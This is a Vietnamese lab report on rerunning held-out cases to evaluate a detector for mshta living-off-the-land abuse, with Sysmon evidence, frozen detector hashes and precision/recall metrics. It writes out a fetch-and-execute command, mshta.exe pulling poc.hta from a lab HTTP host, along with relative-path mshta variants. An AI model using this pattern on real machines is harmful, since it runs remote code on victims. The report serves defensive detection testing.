# Held-out rerun — P03 thành công, V01 blocked (2026-12-10)

## Trạng thái

- **P03 rerun: thành công, TP, rule `M1`.**
- **V01 rerun: vẫn blocked** — mshta chạy đúng user/session nhưng mọi đường dẫn tương đối đều không thực thi.
- **Không tạo `heldout-evaluation-12.json`** vì V01 chưa thành công. Đã tạo bộ **11 ca** = 10 ca cũ + P03 rerun.
- Bộ 10 ca cũ và các artifact cũ vẫn nguyên; các lần thử blocked trước được lưu trong `archive/`.

## Freeze

- HEAD: `ea1824fec57c38b87a6cbea6001baec32a5c64c7`
- Detector vẫn chạy từ `/tmp/lolbin-frozen-ea1824fe`:
  - `detect.py` `e9303f93adece5a83b7399afe17c50369b9cfac869bfa174309f3d70280b43a7`
  - `evaluate.py` `ad2cb5cb432bf6d142a7a8ef3483965a7edb08a3e03551803425cff6a1ce88f7`
  - `export-sysmon.ps1` `053b851b66984412fbd0d56570de8d2d5b164f089cb8407a2cf8d8600fe71ca9`
- Không tune rule/detector, không đổi payload, không đổi Sysmon config, không tắt Defender.

## Kết quả

| Ca | Run ID | Kết quả | Bằng chứng |
|---|---|---|---|
| P03 | `HLD-20261210R-P03` | **TP**, `M1` | marker `True`; guest `10.88.0.10` nhận HTTP `200`; mshta EventID 1 |
| V01 | `HLD-20261210R-V01` | **blocked/excluded** | mshta EventID 1 đúng `LabUser`, session 1, CWD đúng; marker `False` |

### P03 — thay thế `HLD-20261210-P03`

- UFW port 18080 do người dùng mở; rerun không sửa/thêm/xóa rule.
- Host server bind `0.0.0.0:18080`; gọi nội bộ `http://10.88.0.1:18080/poc.hta` trả `200`.
- Guest `10.88.0.10`: `Test-NetConnection` TCP `True`, `Invoke-WebRequest` `200`.
- Chạy `mshta.exe http://10.88.0.1:18080/poc.hta` qua QGA; marker `poc-ok.txt` xuất hiện (`True`).
- Journal `success`; detector bắn `M1`; evaluation `TP`.

HTTP access log có 3 dòng `200`, trong đó hai request từ `10.88.0.10` (kiểm tra trước và lượt mshta tải payload).

### V01 — không thay thế ca cũ

- Scheduled task `InteractiveToken` cho `LabUser` chạy thật: `LAST_RESULT=0`, `LAST_RUN=2026-12-10 20:00:50`.
- Sysmon EventID 1:
  - user `LAB-VM\LabUser`
  - `TerminalSessionId=1`
  - command line `"C:\WINDOWS\System32\mshta.exe" ".\payload_rel.hta"`
  - `CurrentDirectory=C:\Users\Public\lolbin-heldout\`
- Nhưng marker `rel-ok.txt` và `rel-child.txt` đều `False`.
- Kiểm chứng song song trong cùng session/user:
  - absolute path → marker `True`, child `True`
  - `payload_rel.hta` → `False`
  - `".\payload_rel.hta"` → `False`
  - `.\payload_rel.hta` → `False`
- Kết luận: mshta trong môi trường này không thực thi HTA khi command line dùng đường dẫn tương đối, dù CWD và quyền ghi đúng. Không dùng kết quả absolute để thay thế V01; journal ghi `blocked`, evaluation `excluded`.

## Metric bộ 11 ca

10 ca cũ eligible + P03 rerun:

| TP | FP | TN | FN | Precision | Recall | F1 | FPR |
|---:|---:|---:|---:|---:|---:|---:|---:|
| 4 | 3 | 4 | 0 | 0.571 | 1.000 | 0.727 | 0.429 |

Không có bộ 12 ca. Nếu V01 sau này chạy được và có alert, mới có thể lập bộ 12; hiện V01 là excluded, không phải FN.

## File kết quả

- P03 report: `reports/heldout-20261210-rerun/HLD-20261210R-P03/`
  - results, journal `success`, evaluation `TP`, desktop.png
- P03 raw: `raw/heldout-20261210-rerun/HLD-20261210R-P03/`
  - Sysmon, metadata, HTTP access log
- V01 report: `reports/heldout-20261210-rerun/HLD-20261210R-V01/`
  - results, journal `blocked`, evaluation `excluded`, desktop.png
- V01 raw: `raw/heldout-20261210-rerun/HLD-20261210R-V01/`
  - Sysmon, metadata, log 4 biến thể relative/absolute
- Bộ 11 ca:
  - `reports/heldout-20261210-rerun/heldout-evaluation-11.json`
  - `reports/heldout-20261210-rerun/heldout-summary-11.json`
  - `reports/heldout-20261210-rerun/all-results-11.jsonl`
  - `reports/heldout-20261210-rerun/all-journal-11.jsonl`
- Lần thử blocked trước: `archive/HLD-20261210R-P03-blocked-20261210-200354/` và `archive/HLD-20261210R-V01-blocked-20261210-200045/`

## Việc cần làm

Gỡ rule UFW sau khi xong:

```bash
sudo ufw delete allow in on virbr-vruser to any port 18080 proto tcp
```

Sau đó kiểm tra:

```bash
sudo ufw status | grep 18080
```

Không còn dòng 18080 là đã gỡ. VM đã được đưa về `06-heldout-baseline-20261210` (shutoff) sau khi thu thập.
